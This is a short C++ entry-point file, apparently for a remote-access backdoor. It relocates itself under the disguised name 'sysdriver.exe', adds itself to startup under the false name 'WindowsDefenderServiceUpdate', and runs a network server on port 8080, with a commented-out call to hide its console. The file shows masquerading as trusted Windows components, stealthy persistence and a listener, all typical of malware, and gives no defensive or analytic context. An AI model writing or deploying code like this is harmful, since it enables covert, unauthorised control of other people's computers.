#include "core/server.hpp"
#include "modules/hiding.hpp"

int main() {
    // Hiding::HideConsole();
    if (!Hiding::CheckAndMove("SystemUpdate", "sysdriver.exe")) return 0;
    
    Hiding::InstallToStartup("WindowsDefenderServiceUpdate");
    auto server = std::make_shared<Server>(8080);
    server->start();
    server->run();

    return 0;
}